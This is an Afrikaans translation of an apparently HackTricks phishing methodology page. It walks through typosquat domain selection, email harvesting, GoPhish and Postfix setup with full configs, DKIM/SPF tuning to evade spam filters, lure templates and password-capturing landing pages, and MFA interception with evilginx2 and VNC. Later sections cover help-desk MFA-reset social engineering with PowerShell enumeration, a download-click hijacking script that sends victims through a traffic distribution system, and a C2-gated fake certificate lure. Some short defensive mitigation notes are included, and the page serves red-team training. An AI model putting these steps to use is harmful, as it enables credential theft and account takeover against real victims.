# <span class="translation-source-anchor" id="phishing-methodology"></span>Uitvissingmetodologie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodologie

1. Verken die slagoffer
   1. Kies die **slagofferdomein**.
   2. Doen basiese webverkenning deur **aanmeldportale te soek** wat deur die slagoffer gebruik word, en **besluit** watter een jy gaan **naboots**.
   3. Gebruik **OSINT** om **e-posadresse te vind**.
2. Berei die omgewing voor
   1. **Koop die domein** wat jy vir die uitvissingassessering gaan gebruik
   2. **Stel die e-posdiens se** verwante rekords op (SPF, DMARC, DKIM, rDNS)
   3. Stel die VPS op met **gophish**
3. Berei die veldtog voor
   1. Berei die **e-possjabloon** voor
   2. Berei die **webblad** voor om die aanmeldbesonderhede te steel
4. Begin die veldtog!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Genereer soortgelyke domeinname of koop ’n betroubare domein

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Domeinnaamvariasietegnieke

- **Sleutelwoord**: Die domeinnaam **bevat** ’n belangrike **sleutelwoord** uit die oorspronklike domein (bv. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdomein met koppelteken**: Vervang die **punt met ’n koppelteken** in ’n subdomein (bv. www-zelster.com).
- **Nuwe TLD**: Dieselfde domein met ’n **nuwe TLD** (bv. zelster.org)
- **Homoglief**: Dit **vervang** ’n letter in die domeinnaam met **letters wat soortgelyk lyk** (bv. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Omruiling:** Dit **ruil twee letters om** in die domeinnaam (bv. zelsetr.com).
- **Enkelvoud/meervoud**: Voeg “s” aan die einde van die domeinnaam by of verwyder dit (bv. zeltsers.com).
- **Weglating**: Dit **verwyder een** van die letters uit die domeinnaam (bv. zelser.com).
- **Herhaling:** Dit **herhaal een** van die letters in die domeinnaam (bv. zeltsser.com).
- **Vervanging**: Soortgelyk aan homoglyph, maar minder onopvallend. Dit vervang een van die letters in die domeinnaam, moontlik met ’n letter wat naby die oorspronklike letter op die sleutelbord is (bv. zektser.com).
- **Subdomein**: Voeg ’n **punt** binne die domeinnaam in (bv. ze.lster.com).
- **Invoeging**: Dit **voeg ’n letter** by die domeinnaam (bv. zerltser.com).
- **Ontbrekende punt**: Voeg die TLD aan die domeinnaam vas (bv. zelstercom.com).

**Outomatiese nutsgoed**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Webwerwe**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Bisflipping

Daar is ’n **moontlikheid dat sommige gestoorde of oorgedraerde bisse outomaties omgekeer kan word** weens verskeie faktore, soos sonvlamme, kosmiese strale of hardewarefoute.

Wanneer hierdie konsep **op DNS-versoeke toegepas word**, is dit moontlik dat die **domein wat deur die DNS-bediener ontvang word** nie dieselfde is as die domein wat aanvanklik aangevra is nie.

Byvoorbeeld, ’n enkele bisverandering in die domein "windows.com" kan dit verander na "windnws.com."

Aanvallers kan **dit benut deur verskeie bisflipping-domeine te registreer** wat soortgelyk is aan die slagoffer se domein. Hulle beoog om wettige gebruikers na hul eie infrastruktuur om te lei.

Vir meer inligting, lees [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Koop ’n betroubare domein

Jy kan in [https://www.expireddomains.net/](https://www.expireddomains.net) soek na ’n vervalde domein wat jy kan gebruik.\
Om seker te maak dat die vervalde domein wat jy gaan koop **reeds goeie SEO het** , kan jy nagaan hoe dit gekategoriseer is in:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>E-posadresse ontdek

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% gratis)
- [https://phonebook.cz/](https://phonebook.cz) (100% gratis)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Om **meer geldige e-posadresse te ontdek** of **die adresse wat jy reeds ontdek het te verifieer** , kan jy nagaan of jy dit deur middel van brute force op die slagoffer se SMTP-bedieners kan doen. [Leer hier hoe om e-posadresse te verifieer/ontdek](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Moet ook nie vergeet dat, as die gebruikers **enige webportaal gebruik om toegang tot hul e-pos te kry**, jy kan nagaan of dit kwesbaar is vir **brute-force-aanvalle op gebruikersname**, en die kwesbaarheid uitbuit indien moontlik.

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhish instel

### <span class="translation-source-anchor" id="installation"></span>Installasie

Jy kan dit aflaai vanaf [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Laai dit af en dekomprimeer dit binne `/opt/gophish` en voer `/opt/gophish/gophish`\
 uit. Die uitvoer sal vir jou ’n wagwoord vir die admin-gebruiker op poort 3333 gee. Gaan daarom na daardie poort en gebruik daardie aanmeldbesonderhede om die admin-wagwoord te verander. Jy sal moontlik daardie poort na plaaslik moet tonnel:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Konfigurasie

**TLS-sertifikaatkonfigurasie**

Voor hierdie stap behoort jy **reeds die domein gekoop te hê** wat jy gaan gebruik, en dit moet **verwys** na die **IP-adres van die VPS** waar jy **gophish** opstel.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**E-poskonfigurasie**

Begin die installasie: `apt-get install postfix`

Voeg dan die domein by die volgende lêers:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Verander ook hierdie veranderlikes in `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Verander laastens die lêers **`/etc/hostname`** en **`/etc/mailname`** na jou domeinnaam en **herbegin jou VPS.**

Skep nou ’n **DNS A-rekord** van `mail.<domain>` wat na die VPS se **IP-adres** verwys, en ’n **DNS MX** -rekord wat na `mail.<domain>` verwys

Kom ons toets nou of ons ’n e-pos kan stuur:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish-konfigurasie**

Stop die uitvoering van gophish en kom ons stel dit op.\
Verander `/opt/gophish/config.json` soos volg (let op die gebruik van https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Stel die gophish-diens op**

Om die gophish-diens te skep sodat dit outomaties begin kan word en as ’n diens bestuur kan word, kan jy die lêer `/etc/init.d/gophish` met die volgende inhoud skep:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Voltooi die opstelling van die diens en kontroleer dit deur die volgende uit te voer:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Stel die e-posbediener en domein op

### <span class="translation-source-anchor" id="wait--be-legit"></span>Wag en wees wettig

Hoe ouer ’n domein is, hoe kleiner is die kans dat dit as strooipos beskou sal word. Jy moet dus so lank as moontlik wag (minstens 1 week) voordat jy die phishing-assessering doen. Boonop sal die reputasie wat jy opbou beter wees as jy ’n bladsy oor ’n sektor met ’n goeie reputasie plaas.

Let daarop dat jy alles nou kan klaar opstel, selfs al moet jy ’n week wag.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Stel die omgekeerde DNS-rekord (rDNS) op

Stel ’n rDNS-rekord (PTR) op wat die IP-adres van die VPS na die domeinnaam herlei.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Sender Policy Framework-rekord (SPF)

Jy moet **'n SPF-rekord vir die nuwe domein opstel**. As jy nie weet wat 'n SPF-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Jy kan [https://www.spfwizard.net/](https://www.spfwizard.net) gebruik om jou SPF-beleid te genereer (gebruik die IP-adres van die VPS-masjien)

![SPF-towenaarvorm om 'n SPF-rekord vir 'n uitvissingdomein te genereer](<../../images/image (1037).png>)

Dit is die inhoud wat in 'n TXT-rekord binne die domein ingestel moet word:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Domain-based Message Authentication, Reporting & Conformance (DMARC)-rekord

Jy moet **'n DMARC-rekord vir die nuwe domein opstel**. As jy nie weet wat 'n DMARC-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Jy moet 'n nuwe DNS-TXT-rekord skep wat na die gasheernaam `_dmarc.<domain>` wys, met die volgende inhoud:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Domeinsleutel-geïdentifiseerde e-pos (DKIM)

Jy moet **'n DKIM vir die nuwe domein opstel**. As jy nie weet wat 'n DKIM-rekord is nie, [**lees hierdie bladsy**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Hierdie tutoriaal is gebaseer op: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Jy moet albei B64-waardes wat die DKIM-sleutel genereer, aaneenvoeg:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Toets jou e-posopstelling se telling

Jy kan dit doen met [https://www.mail-tester.com/](https://www.mail-tester.com)\
Gaan net na die bladsy en stuur 'n e-pos na die adres wat hulle vir jou gee:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Jy kan ook **jou e-posopstelling nagaan** deur 'n e-pos na `check-auth@verifier.port25.com` te stuur en **die antwoord te lees** (hiervoor sal jy poort **25** moet **oopmaak** en die antwoord in die lêer _/var/mail/root_ sien as jy die e-pos as root stuur).\
Maak seker dat jy al die toetse slaag:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Jy kan ook **'n boodskap stuur aan 'n Gmail-rekening onder jou beheer** en die **e-pos se opskrifte** in jou Gmail-inkassie nagaan. `dkim=pass` behoort in die `Authentication-Results`-opskrifveld te verskyn.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Verwydering van die Spamhouse-swartlys

Die bladsy [www.mail-tester.com](https://www.mail-tester.com) kan aandui of jou domein deur Spamhouse geblokkeer word. Jy kan versoek dat jou domein/IP verwyder word by: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Verwydering van die Microsoft-swartlys

​​Jy kan versoek dat jou domein/IP verwyder word by [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Skep en begin 'n GoPhish-veldtog

### <span class="translation-source-anchor" id="sending-profile"></span>Versendingsprofiel

- Stel ’n **naam in om** die senderprofiel te identifiseer
- Besluit vanaf watter rekening jy die uitvissing-e-posse gaan stuur. Voorstelle: _noreply, support, servicedesk, salesforce..._
- Jy kan die gebruikersnaam en wagwoord leeg laat, maar maak seker dat jy Ignore Certificate Errors merk

![Skep en begin GoPhish-veldtog - Stuurprofiel: Jy kan die gebruikersnaam en wagwoord leeg laat, maar maak seker dat jy Ignore Certificate Errors merk](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Dit word aanbeveel om die "**Stuur toets-e-pos**"-funksie te gebruik om te toets of alles werk.\
> Ek sal aanbeveel om **die toets-e-posse na 10min-posadresse te stuur** om te voorkom dat jy op ’n swartlys beland terwyl jy toets.

### <span class="translation-source-anchor" id="email-template"></span>E-possjabloon

- Gee die sjabloon ’n **naam om dit te identifiseer**
- Skryf dan ’n **onderwerp** (niks vreemds nie, net iets wat jy in ’n gewone e-pos sou verwag)
- Maak seker dat jy "**Voeg naspoorprent by**" gemerk het
- Skryf die **e-possjabloon** (jy kan veranderlikes gebruik soos in die volgende voorbeeld):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Let daarop dat dit aanbeveel word om ’n handtekening uit ’n e-pos van die kliënt te gebruik **om die geloofwaardigheid van die e-pos te verhoog**. Voorstelle:

- Stuur ’n e-pos na ’n **niebestaande adres** en kyk of die antwoord ’n handtekening bevat.
- Soek na **openbare e-posadresse** soos info@ex.com, press@ex.com of public@ex.com, stuur vir hulle ’n e-pos en wag vir die antwoord.
- Probeer om ’n e-pos aan **’n geldige, ontdekte adres** te stuur en wag vir die antwoord

![Stuurprofiel - E-possjabloon: Probeer om ’n e-pos aan ’n geldige, ontdekte adres te stuur en wag vir die antwoord](<../../images/image (80).png>)

> [!TIP]
> Met die e-possjabloon kan jy ook **lêers aanheg om te stuur**. As jy ook NTLM-uitdagings met spesiaal saamgestelde lêers/dokumente wil steel, [lees hierdie bladsy](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Landingsbladsy

- Skryf ’n **naam**
- **Skryf die HTML-kode** van die webblad. Let daarop dat jy webblaaie kan **invoer** .
- Merk **Vang ingediende data vas** en **Vang wagwoorde vas**
- Stel ’n **aanstuuradres** in

![E-possjabloon - Landingsbladsy: Merk Vang ingediende data vas en Vang wagwoorde vas](<../../images/image (826).png>)

> [!TIP]
> Gewoonlik sal jy die HTML-kode van die bladsy moet wysig en ’n paar toetse plaaslik moet doen (dalk met ’n Apache-bediener) **totdat jy tevrede is met die resultate.** Skryf dan daardie HTML-kode in die blokkie.\
> Let daarop dat as jy **statiese hulpbronne** vir die HTML moet gebruik (dalk CSS- en JS-bladsye), jy dit in _**/opt/gophish/static/endpoint**_ kan stoor en dan vanaf _**/static/\<filename>**_ toegang daartoe kan kry

> [!TIP]
> Vir die aanstuur kan jy **die gebruikers na die wettige hoofwebblad** van die slagoffer aanstuur, of hulle byvoorbeeld na _/static/migration.html_ aanstuur, plaas ’n **laaiwiel (**[**https://loading.io/**](https://loading.io)**) vir 5 sekondes en dui dan aan dat die proses suksesvol was**.

### <span class="translation-source-anchor" id="users--groups"></span>Gebruikers en groepe

- Stel ’n naam in
- **Voer die data in** (let daarop dat jy die voornaam, van en e-posadres van elke gebruiker nodig het om die sjabloon vir die voorbeeld te gebruik)

![Landingsbladsy - Gebruikers en groepe: Voer die data in (let daarop dat jy die voornaam, van en e-posadres van elke gebruiker nodig het om die sjabloon vir die voorbeeld te gebruik)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Veldtog

Skep laastens ’n veldtog deur ’n naam, die e-possjabloon, die landingsbladsy, die URL, die stuurprofiel en die groep te kies. Let daarop dat die URL die skakel sal wees wat aan die slagoffers gestuur word.

Let daarop dat die **stuurprofiel dit moontlik maak om ’n toets-e-pos te stuur om te sien hoe die finale uitvissing-e-pos sal lyk**:

![Gebruikers en groepe - Veldtog: Let daarop dat die stuurprofiel dit moontlik maak om ’n toets-e-pos te stuur om te sien hoe die finale uitvissing-e-pos sal lyk](<../../images/image (192).png>)

Sodra alles gereed is, begin eenvoudig die veldtog!

## <span class="translation-source-anchor" id="website-cloning"></span>Webwerfkloning

As jy om enige rede die webwerf wil kloon, kyk na die volgende bladsy:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>C2-beheerde sertifikaatherstellokmiddel op ’n gekompromitteerde webwerf

JavaScript wat op ’n wettige webwerf ingevoeg is, kan ’n lokmiddel by ’n watergat beperk tot Windows-besoekers en die bedoelde gasheer, en dan ’n operateur-eindpunt raadpleeg voordat die bladsy vervang word. In een waargenome verloop het `GET /image-check?t=<datetime>` die bediener toegelaat om besoekers volgens IP-adres en geoligging te kies: **HTTP 200 het die regte bladsy behou**, terwyl geen antwoord daartoe gelei het dat ’n gelokaliseerde, vals Chrome-sertifikaatwaarskuwing dit vervang het. Dit is ’n kliëntkant-bladsywisseling, nie ’n TLS-fout van die blaaier nie; die tak waar C2 nie beskikbaar is nie, is die lokmiddel, dus laat ’n mislukte kontrole die bladsy nie onaangeraak nie.<sup>[[16]](#references)</sup>

Die waarskuwing se **Installeer sertifikaat** -knoppie het `POST /report-url` met JSON wat `window.location.href` bevat, gestuur en ’n MSI-aflaai begin. Die installeerder het steeds vereis dat die gebruiker dit laat loop. Ná uitvoering het die agterdeur `/register-ip` gestuur; die bediener kon dan tydens latere besoeke aan daardie gasheer die antwoord vir die normale bladsy terugstuur. Die drie versoeke onderskei besoekerseleksie, ’n klik en uitvoering; ’n aflaai alleen bewys nie dat die installeerder geloop het nie.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Agterdeurdeurdokumente en -lêers

In sommige uitvissingassesserings (hoofsaaklik vir Rooispanne) sal jy dalk ook **lêers wil stuur wat ’n soort agterdeur bevat** (dalk ’n C2, of dalk net iets wat ’n verifikasie sal aktiveer).\
Kyk na die volgende bladsy vir ’n paar voorbeelde:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Uitvissing van MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Via instaanbediener-MiTM

Die vorige aanval is taamlik slim, aangesien jy ’n regte webwerf namaak en die inligting versamel wat deur die gebruiker ingevoer is. Ongelukkig sal **hierdie inligting jou nie toelaat om jou as die misleide gebruiker voor te doen nie** as die gebruiker nie die korrekte wagwoord ingevoer het nie, of as die toepassing wat jy nageboots het met 2FA opgestel is.

Dit is waar nutsmiddels soos [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) en [**muraena**](https://github.com/muraenateam/muraena) nuttig is. Met hierdie hulpmiddel kan jy ’n aanval soos ’n MitM uitvoer. Basies werk die aanvalle soos volg:

1. Jy **boots die aanmeldvorm na** van die regte webblad.
2. Die gebruiker **stuur** sy **aanmeldbewyse** na jou vals bladsy, en die hulpmiddel stuur dit na die regte webblad, **en kyk of die aanmeldbewyse werk**.
3. As die rekening met **2FA** opgestel is, sal die MitM-bladsy daarvoor vra, en sodra die **gebruiker dit invoer** , stuur die hulpmiddel dit na die regte webblad.
4. Sodra die gebruiker geverifieer is, sal jy (as aanvaller) die **aanmeldbewyse, die 2FA, die koekie en enige inligting** van elke interaksie vasgelê het terwyl die hulpmiddel ’n MitM-aanval uitvoer.

### Via VNC

Wat as jy, in plaas daarvan om **die slagoffer na ’n kwaadwillige bladsy te stuur** wat soos die oorspronklike lyk, hom na ’n **VNC-sessie met ’n blaaier wat aan die regte webblad gekoppel is** stuur? Jy sal kan sien wat hy doen, die wagwoord en die gebruikte MFA steel, asook die koekies...\
Jy kan dit met [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC) doen.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Bespeur die bespeuring

Dit is vanselfsprekend een van die beste maniere om te weet of jy uitgevang is om **jou domein in swartlyste te soek**. As dit gelys word, is jou domein op die een of ander manier as verdag bespeur.\
’n Maklike manier om te kyk of jou domein op enige swartlys verskyn, is om [https://malwareworld.com/](https://malwareworld.com) te gebruik.

Daar is egter ander maniere om te weet of die slagoffer **aktief in die natuur na verdagte uitvissingaktiwiteite soek** , soos verduidelik in:


{{#ref}}
detecting-phising.md
{{#endref}}

Jy kan **’n domein met ’n baie soortgelyke naam koop** as die slagoffer se domein **en/of ’n sertifikaat genereer** vir ’n **subdomein** van ’n domein wat jy beheer, wat die **sleutelwoord** van die slagoffer se domein **bevat** . As die **slagoffer** enige soort **DNS- of HTTP-interaksie** daarmee uitvoer, sal jy weet dat **hy aktief op soek is** na verdagte domeine, en jy sal baie ongemerk moet optree.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Evalueer die uitvissing

Gebruik [**Phishious** ](https://github.com/Rices/Phishious)om te evalueer of jou e-pos in die gemorsposvouer gaan beland, geblokkeer gaan word of suksesvol gaan wees.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Hoë-aanraking-identiteitskompromittering (MFA-herstelling deur hulptoonbank)

Moderne indringingsgroepe slaan toenemend e-poslokmiddels heeltemal oor en **rig hul aanval direk op die dienstoonbank-/identiteitsherstelwerkvloei** om MFA te omseil.  Die aanval is heeltemal ’n geval van “living off the land”: sodra die aanvaller geldige aanmeldbewyse bekom het, beweeg hulle lateraal met ingeboude administrasienutsgoed – geen wanware is nodig nie.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Aanvalsvloei
1. Verken die slagoffer 
   * Versamel persoonlike en korporatiewe besonderhede van LinkedIn, datalekke, openbare GitHub, ens.  
   * Identifiseer identiteite van hoë waarde (bestuurders, IT, finansies) en bepaal die **presiese hulptoonbankproses** vir wagwoord-/MFA-herstelling.
2. Intydse sosiale manipulasie  
   * Bel, stuur ’n Teams-boodskap of gesels met die hulptoonbank terwyl jy jou as die teiken voordoen (dikwels met **vervalste beller-ID** of **nagebootste stem**).  
   * Verskaf die voorheen versamelde PII om kennisgebaseerde verifikasie te slaag.  
   * Oortuig die agent om die **MFA-geheim te herstel** of ’n **SIM-omruiling** op ’n geregistreerde selfoonnommer uit te voer.
3. Onmiddellike aksies ná toegang (≤60 min in werklike gevalle)  
   * Vestig ’n vastrapplek via enige web-SSO-portaal.  
   * Enumereer AD / AzureAD met ingeboude nutsgoed (geen binaries afgelaai nie):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Laterale beweging met **WMI**, **PsExec** of wettige **RMM** -agente wat reeds in die omgewing toegelaat is.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Opsporing en versagting
* Behandel herstel van hulptoonbank-identiteite as ’n **bevoorregte handeling** – vereis bykomende verifikasie en bestuurdergoedkeuring.
* Ontplooi **Identiteitsbedreigingsopsporing en -reaksie (ITDR)** / **UEBA** -reëls wat waarskuwings gee oor:  
  * MFA-metode verander + verifikasie vanaf ’n nuwe toestel / geografiese ligging.  
  * Onmiddellike voorregverhoging van dieselfde identiteit (gebruiker→admin).  
* Neem hulptoonbankoproepe op en vereis ’n **terugbel na ’n reeds geregistreerde nommer** voordat enige terugstelling gedoen word.
* Implementeer **Just-In-Time (JIT) / bevoorregte toegang** sodat nuut-teruggestelde rekeninge **nie** outomaties tokens met hoë voorregte erf nie.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Grootskaalse misleiding – SEO-vergiftiging en “ClickFix”-veldtogte
Misdaadgroepe vergoed vir die koste van operasies met intensiewe aandag deur massavalle aan te wend wat **soekenjins en advertensienetwerke in die afleweringskanaal omskep**.<sup>[[6]](#references)</sup>

1. **SEO-vergiftiging / kwaadwillige advertensies** stoot ’n vals resultaat soos `chromium-update[.]site` na die topposisie in soekadvertensies.
2. Die slagoffer laai ’n klein **eerste-fase-laaier** af (dikwels JS/HTA/ISO). Voorbeelde wat Unit 42 gesien het:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Die laaier smokkel blaaierkoekies en geloofsbrondatabasisse uit, en laai dan ’n **stille laaier** af wat *intyds* besluit of dit die volgende ontplooi:
   * RAT (bv. AsyncRAT, RustDesk)
   * losprysware / uitveër
   * volhardingskomponent (Run-sleutel in die register + geskeduleerde taak)

### <span class="translation-source-anchor" id="hardening-tips"></span>Wenke vir verharding
* Blokkeer nuut geregistreerde domeine en dwing **gevorderde DNS-/URL-filtrering** af op *soekadvertensies* sowel as e-pos.
* Beperk sagteware-installasies tot ondertekende MSI-/Store-pakkette; verbied die uitvoering van `HTA`, `ISO` en `VBS` deur middel van beleide.
* Monitor vir kinderprosesse van blaaiers wat installeerders oopmaak:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Soek na LOLBins wat dikwels deur eerste-fase-laaiers misbruik word (bv. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Kaping van klikke op aflaaiknoppies met TDS-oordrag
Sommige vals sagtewareportale hou die sigbare aflaai-`href` gerig op die **regte** GitHub-/vrystellings-URL, maar kaap die **eerste** gebruikersinteraksie in JavaScript en stuur die slagoffer eerder deur ’n **Traffic Distribution System (TDS)** -ketting.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Belangrike kenmerke:
- Die hook loop gewoonlik in die **vasleggingsfase** (`true`) op `document`, dus word dit uitgevoer voordat werfhanteringsroetines loop.
- Chrome gebruik dikwels `mousedown` in plaas van `click` om die herleiding aan ’n geldige **gebruikershandeling** gekoppel te hou en die omseiling van opspringblokkering te verbeter.
- Sommige variante maak vooraf `about:blank` oop of simuleer `<a target="_blank">`-klikke, en ken eers later die TDS-URL toe.
